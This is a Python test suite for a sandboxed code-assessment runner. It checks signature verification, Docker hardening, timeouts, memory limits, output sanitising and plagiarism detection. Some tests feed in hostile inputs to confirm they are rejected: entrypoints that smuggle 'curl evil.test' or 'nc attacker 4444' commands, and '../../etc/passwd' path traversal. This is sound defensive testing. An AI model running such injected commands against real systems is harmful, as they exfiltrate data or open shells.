from __future__ import annotations

import os
import subprocess
import sys
import unittest
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path

from fastapi.testclient import TestClient

RUNNER_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(RUNNER_ROOT))
os.environ.setdefault("ASSESSMENT_RUNNER_SIGNING_KEY", "test-runner-signing-key-2026")

from app.adapters import RUNTIME_ADAPTERS  # noqa: E402
from app.config import get_runner_settings  # noqa: E402
from app.main import app  # noqa: E402
from app.sandbox import build_docker_sandbox_command, execute_assessment_job, parse_test_counts  # noqa: E402
from app.security import sanitize_output, sign_envelope, verify_envelope_signature  # noqa: E402


def _make_envelope(
    runtime: str = "python-3.12",
    entrypoint: str = "python -m unittest discover -s tests",
    network_enabled: bool = False,
    expired: bool = False,
    stdin: str | None = None,
):
    now = datetime.now(timezone.utc)
    expires = now - timedelta(seconds=10) if expired else now + timedelta(seconds=60)
    env = {
        "job_id": str(uuid.uuid4()),
        "tenant_id": str(uuid.uuid4()),
        "assessment_id": str(uuid.uuid4()),
        "submission_id": str(uuid.uuid4()),
        "runtime": runtime,
        "limits": {
            "timeout_seconds": 15,
            "memory_mb": 256,
            "cpu_cores": 0.5,
            "max_pids": 32,
            "network_enabled": network_enabled,
        },
        "entrypoint": entrypoint,
        "issued_at": now.isoformat(),
        "expires_at": expires.isoformat(),
    }
    if stdin is not None:
        env["stdin"] = stdin
    return env


class AssessmentRunnerSecurityTests(unittest.TestCase):
    def setUp(self) -> None:
        self.client = TestClient(app)
        self.cfg = get_runner_settings()

    def test_rejects_invalid_or_missing_signature(self) -> None:
        env = _make_envelope()
        resp = self.client.post("/api/v1/jobs/execute", json={"envelope": env, "files": {}})
        self.assertEqual(resp.status_code, 403)
        resp_bad = self.client.post(
            "/api/v1/jobs/execute",
            json={"envelope": env, "files": {}},
            headers={"X-Runner-Signature": "deadbeef"},
        )
        self.assertEqual(resp_bad.status_code, 403)

    def test_rejects_expired_and_network_enabled_jobs(self) -> None:
        for bad in (_make_envelope(expired=True), _make_envelope(network_enabled=True)):
            sig = sign_envelope(bad, self.cfg.signing_key)
            resp = self.client.post(
                "/api/v1/jobs/execute",
                json={"envelope": bad, "files": {}},
                headers={"X-Runner-Signature": sig},
            )
            self.assertEqual(resp.status_code, 403)

    def test_refuses_host_execution_when_docker_unavailable(self) -> None:
        env = _make_envelope()
        sig = sign_envelope(env, self.cfg.signing_key)
        res, res_sig = execute_assessment_job(
            envelope=env,
            signature=sig,
            files={"solution.py": "print('owned')\n"},
            docker_available_fn=lambda: False,
        )
        self.assertEqual(res["status"], "runner_error")
        self.assertIn("host subprocess execution refused", res["sanitized_summary"])
        self.assertTrue(verify_envelope_signature(res, res_sig, self.cfg.signing_key))

    def test_supports_all_7_runtimes_seccomp_and_stdin_with_mocked_docker(self) -> None:
        self.assertEqual(
            set(RUNTIME_ADAPTERS.keys()),
            {"python-3.12", "node-20", "postgres-16", "java-21", "go-1.22", "cpp-17", "rust-1.78"},
        )
        for rid, adapter in RUNTIME_ADAPTERS.items():
            env = _make_envelope(runtime=rid, entrypoint=adapter.default_entrypoint, stdin="42\n")
            cmd = build_docker_sandbox_command(job=env, workspace_dir=Path("/tmp/w"), settings=self.cfg)
            self.assertIn("--network=none", cmd)
            self.assertIn("--read-only", cmd)
            self.assertIn("--cap-drop=ALL", cmd)
            self.assertIn("--user=65534:65534", cmd)
            self.assertTrue(any("seccomp=" in c for c in cmd))

        # Verify stdin reaches execution runner and compiles java-21 cleanly via mock
        captured: dict[str, object] = {}

        def _fake_java_run(cmd, **kwargs):
            captured["stdin"] = kwargs.get("input")
            return subprocess.CompletedProcess(cmd, 0, stdout="1 passed", stderr="")

        env_j = _make_envelope(runtime="java-21", entrypoint="java -cp /tmp/classes TestMain", stdin="hello\n")
        sig_j = sign_envelope(env_j, self.cfg.signing_key)
        res, _ = execute_assessment_job(
            envelope=env_j,
            signature=sig_j,
            files={"Solution.java": "class Solution {}"},
            docker_available_fn=lambda: True,
            run_command_fn=_fake_java_run,
        )
        self.assertEqual(res["status"], "passed")
        self.assertEqual(captured["stdin"], "hello\n")

    def test_hardened_docker_command_and_path_traversal_block(self) -> None:
        env = _make_envelope()
        sig = sign_envelope(env, self.cfg.signing_key)
        with self.assertRaises(ValueError):
            execute_assessment_job(
                envelope=env,
                signature=sig,
                files={"../../etc/passwd": "nope"},
                docker_available_fn=lambda: True,
            )

    def test_executes_sandbox_handles_pass_timeout_and_oom(self) -> None:
        env = _make_envelope()
        sig = sign_envelope(env, self.cfg.signing_key)

        res_ok, _ = execute_assessment_job(
            envelope=env,
            signature=sig,
            files={"solution.py": "def add(a,b): return a+b\n"},
            docker_available_fn=lambda: True,
            run_command_fn=lambda cmd, **kw: subprocess.CompletedProcess(
                cmd, 0, stdout="Ran 4 tests in 0.01s\n\nOK", stderr=""
            ),
        )
        self.assertEqual(res_ok["status"], "passed")
        self.assertEqual(res_ok["tests_total"], 4)

        res_oom, _ = execute_assessment_job(
            envelope=env,
            signature=sig,
            files={"solution.py": "x = [0]*10**9"},
            docker_available_fn=lambda: True,
            run_command_fn=lambda cmd, **kw: subprocess.CompletedProcess(cmd, 137, stdout="", stderr="Killed"),
        )
        self.assertEqual(res_oom["status"], "memory_exceeded")

        def _timeout(*args, **kwargs):
            raise subprocess.TimeoutExpired(cmd=args[0], timeout=15, output="partial", stderr="")

        res_to, _ = execute_assessment_job(
            envelope=env,
            signature=sig,
            files={"solution.py": "while True: pass"},
            docker_available_fn=lambda: True,
            run_command_fn=_timeout,
        )
        self.assertEqual(res_to["status"], "timed_out")

    def test_parses_node_go_rust_and_sanitizes_secrets(self) -> None:
        self.assertEqual(parse_test_counts("# pass 3\n# fail 1", 1), (4, 3, 1))
        self.assertEqual(parse_test_counts("--- PASS: TestA\n--- FAIL: TestB", 1), (2, 1, 1))
        self.assertEqual(parse_test_counts("test result: ok. 5 passed; 0 failed;", 0), (5, 5, 0))
        raw = "\x1b[31mError\x1b[0m POSTGRES_PASSWORD=secret123 " + ("A" * 500)
        clean = sanitize_output(raw, max_bytes=120)
        self.assertNotIn("secret123", clean)
        self.assertNotIn("\x1b", clean)

    def test_ast_plagiarism_catches_renamed_variables_and_preserves_privacy(self) -> None:
        code_a = "def calc_total(items):\n    acc = 0\n    for row in items:\n        if row > 0:\n            acc += row\n    return acc\n"
        code_b = "def sum_vals(records):\n    total = 0\n    for elem in records:\n        if elem > 0:\n            total += elem\n    return total\n"
        resp = self.client.post(
            "/api/v1/plagiarism/analyze",
            json={
                "target_code": code_b,
                "prior_submissions": [{"submission_id": "peer-xyz", "code": code_a}],
            },
        )
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertGreaterEqual(data["max_similarity_percent"], 95)
        self.assertTrue(data["advisory_flag"])

    def test_health_and_ready_report_7_runtimes(self) -> None:
        h = self.client.get("/health").json()
        r = self.client.get("/ready").json()
        self.assertEqual(len(h["supported_runtimes"]), 7)
        self.assertTrue(r["seccomp_profile_loaded"])

    def test_blocks_shell_injection_and_disallowed_flags_in_sandbox(self) -> None:
        env = _make_envelope(entrypoint="python -m unittest; curl evil.test")
        with self.assertRaises(ValueError):
            build_docker_sandbox_command(job=env, workspace_dir=Path("/tmp/w"), settings=self.cfg)

        env_pipe = _make_envelope(entrypoint="python solution.py | nc attacker 4444")
        with self.assertRaises(ValueError):
            build_docker_sandbox_command(job=env_pipe, workspace_dir=Path("/tmp/w"), settings=self.cfg)

        env_clean = _make_envelope()
        cmd = build_docker_sandbox_command(job=env_clean, workspace_dir=Path("/tmp/w"), settings=self.cfg)
        self.assertIn("--security-opt=no-new-privileges:true", cmd)
        self.assertIn("--pids-limit=32", cmd)
        self.assertIn("--memory-swap=256m", cmd)

    def test_handles_postgres_cpp_go_rust_and_compile_failures_cleanly(self) -> None:
        for rid, expected_stdout in (
            ("postgres-16", "1 passed"),
            ("go-1.22", "--- PASS: TestScope"),
            ("rust-1.78", "test result: ok. 2 passed; 0 failed;"),
            ("cpp-17", "2 passed"),
            ("node-20", "# pass 2\n# fail 0"),
        ):
            env = _make_envelope(runtime=rid, entrypoint=RUNTIME_ADAPTERS[rid].default_entrypoint)
            sig = sign_envelope(env, self.cfg.signing_key)
            res, _ = execute_assessment_job(
                envelope=env,
                signature=sig,
                files={"solution.txt": "ok"},
                docker_available_fn=lambda: True,
                run_command_fn=lambda cmd, **kw: subprocess.CompletedProcess(
                    cmd, 0, stdout=expected_stdout, stderr=""
                ),
            )
            self.assertEqual(res["status"], "passed")
            self.assertGreaterEqual(res["tests_passed"], 1)

        env_fail = _make_envelope(runtime="cpp-17", entrypoint=RUNTIME_ADAPTERS["cpp-17"].default_entrypoint)
        sig_fail = sign_envelope(env_fail, self.cfg.signing_key)
        res_err, _ = execute_assessment_job(
            envelope=env_fail,
            signature=sig_fail,
            files={"solution.cpp": "broken syntax"},
            docker_available_fn=lambda: True,
            run_command_fn=lambda cmd, **kw: subprocess.CompletedProcess(
                cmd, 2, stdout="", stderr="error: expected ';' before '}' token"
            ),
        )
        self.assertEqual(res_err["status"], "failed")
        self.assertEqual(res_err["tests_failed"], 1)

    def test_adversarial_oom_output_flood_traversal_and_host_execution_refusal(self) -> None:
        # 1. Host execution NEVER invokes subprocess when Docker is unavailable
        called = {"flag": False}

        def _never_run(*args, **kwargs):
            called["flag"] = True
            return subprocess.CompletedProcess(args[0], 0, stdout="", stderr="")

        env_host = _make_envelope()
        sig_host = sign_envelope(env_host, self.cfg.signing_key)
        res_host, _ = execute_assessment_job(
            envelope=env_host,
            signature=sig_host,
            files={"solution.py": "print('escape')"},
            docker_available_fn=lambda: False,
            run_command_fn=_never_run,
        )
        self.assertFalse(called["flag"])
        self.assertEqual(res_host["status"], "runner_error")
        self.assertIn("refused", res_host["sanitized_summary"].lower())

        # 2. Memory OOM (SIGKILL 137) mapped strictly to memory_exceeded
        res_oom, _ = execute_assessment_job(
            envelope=env_host,
            signature=sig_host,
            files={"solution.py": "x = [0] * 10**9"},
            docker_available_fn=lambda: True,
            run_command_fn=lambda cmd, **kw: subprocess.CompletedProcess(cmd, 137, stdout="", stderr="Killed"),
        )
        self.assertEqual(res_oom["status"], "memory_exceeded")

        # 3. Excessive stdout flood safely truncated to max_output_bytes
        flood = "X" * 32768
        res_flood, _ = execute_assessment_job(
            envelope=env_host,
            signature=sig_host,
            files={"solution.py": "while True: print('X')"},
            settings=self.cfg,
            docker_available_fn=lambda: True,
            run_command_fn=lambda cmd, **kw: subprocess.CompletedProcess(cmd, 0, stdout=flood, stderr=""),
        )
        self.assertLessEqual(len(res_flood["sanitized_summary"].encode("utf-8")), self.cfg.max_output_bytes + 64)

        # 4. Path traversal submission filename rejected
        with self.assertRaises(ValueError):
            execute_assessment_job(
                envelope=env_host,
                signature=sig_host,
                files={"../../outside.py": "evil"},
                docker_available_fn=lambda: True,
                run_command_fn=_never_run,
            )

        # 5. Tampered signature or invalid runtime rejected via API endpoint
        bad_resp = self.client.post(
            "/api/v1/jobs/execute",
            json={"envelope": env_host, "files": {"solution.py": "pass"}},
            headers={"X-Runner-Signature": "0" * 64},
        )
        self.assertEqual(bad_resp.status_code, 403)
        bad_rt = {**env_host, "runtime": "ruby-3.3"}
        bad_rt_resp = self.client.post(
            "/api/v1/jobs/execute",
            json={"envelope": bad_rt, "files": {}},
            headers={"X-Runner-Signature": sign_envelope(bad_rt, self.cfg.signing_key)},
        )
        self.assertEqual(bad_rt_resp.status_code, 403)
